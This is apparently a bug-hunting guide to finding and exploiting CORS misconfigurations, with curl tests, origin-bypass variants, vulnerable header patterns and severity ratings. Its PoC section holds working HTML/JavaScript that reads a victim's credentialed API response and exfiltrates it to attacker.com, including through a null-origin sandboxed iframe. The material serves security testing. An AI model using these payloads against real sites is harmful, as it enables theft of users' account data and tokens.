# Hunt: CORS Misconfiguration

## What Is CORS

CORS controls which origins can make cross-origin requests to an API. Misconfigurations allow attacker-controlled sites to read responses with the victim's credentials.

## Testing CORS

### Step 1: Check Baseline
```bash
curl -s -I -X GET "https://api.target.com/v1/user/profile" \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Origin: https://attacker.com"
```

Look for:
```
Access-Control-Allow-Origin: https://attacker.com   ← reflected origin
Access-Control-Allow-Credentials: true               ← credentials allowed
```

### Step 2: Try Variations

```bash
# Origin reflection
Origin: https://attacker.com
Origin: null

# Prefix bypass (trusts *.target.com)
Origin: https://target.com.attacker.com

# Suffix bypass (trusts target.com)
Origin: https://attackertarget.com

# Subdomain takeover (find dangling subdomain of target)
Origin: https://dangling.target.com

# Protocol variation
Origin: http://target.com   (HTTP instead of HTTPS)

# Null origin (file://, sandboxed iframe)
Origin: null
```

## Vulnerable Patterns in Headers

```
# Misconfiguration 1: Origin reflection
Access-Control-Allow-Origin: <whatever you sent>
Access-Control-Allow-Credentials: true

# Misconfiguration 2: Trusts null
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true

# Misconfiguration 3: Wildcard + credentials (browsers reject this, but check)
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true  ← browsers reject combo but server is buggy

# Misconfiguration 4: Trusts subdomain
Access-Control-Allow-Origin: https://any-subdomain.target.com
Access-Control-Allow-Credentials: true
```

## PoC Exploit

```html
<!-- Save as exploit.html on attacker.com -->
<!DOCTYPE html>
<html>
<body>
<h2>CORS PoC</h2>
<pre id="output">Loading...</pre>
<script>
  fetch('https://api.target.com/v1/user/profile', {
    credentials: 'include'
  })
  .then(r => r.text())
  .then(data => {
    document.getElementById('output').textContent = data;
    // Exfiltrate
    fetch('https://attacker.com/exfil?data=' + encodeURIComponent(data));
  })
  .catch(e => {
    document.getElementById('output').textContent = 'Error: ' + e;
  });
</script>
</body>
</html>
```

### Null Origin PoC (via sandboxed iframe)
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" 
  srcdoc="<script>
    fetch('https://api.target.com/v1/user/profile', {credentials:'include'})
    .then(r=>r.text())
    .then(d=>top.postMessage(d,'*'))
  </script>">
</iframe>
<script>
  window.addEventListener('message', e => {
    fetch('https://attacker.com/exfil?data=' + encodeURIComponent(e.data));
  });
</script>
```

## High-Impact API Endpoints to Test

```
/api/user/profile
/api/account/settings
/api/billing
/api/keys
/api/tokens
/api/admin
/api/v1/me
/api/internal/*
```

## Chaining CORS with XSS

If a trusted subdomain has XSS:
1. Find XSS on `sub.target.com`
2. That subdomain is likely trusted by CORS on `api.target.com`
3. Use XSS to make credentialed request to `api.target.com`
4. Exfiltrate sensitive data

## Tools

```bash
# CORStest
python3 corstest.py -u https://target.com -c "session=YOUR_SESSION"

# Corsy
python3 corsy.py -u https://target.com -H "Cookie: session=YOURSESSION"

# Manual curl loop
for ORIGIN in "https://evil.com" "null" "https://target.com.evil.com" "https://eviltarget.com"; do
  echo "Testing: $ORIGIN"
  curl -sI "https://api.target.com/v1/me" \
    -H "Origin: $ORIGIN" \
    -H "Cookie: session=YOURSESSION" | grep -i "access-control"
done
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| CORS + credentials on account data | High-Critical |
| CORS + credentials on API keys / tokens | Critical |
| CORS reflection on unauthenticated endpoint | Low-Medium |
| Subdomain takeover enables CORS bypass | Critical |
| Null origin + credentials | High |
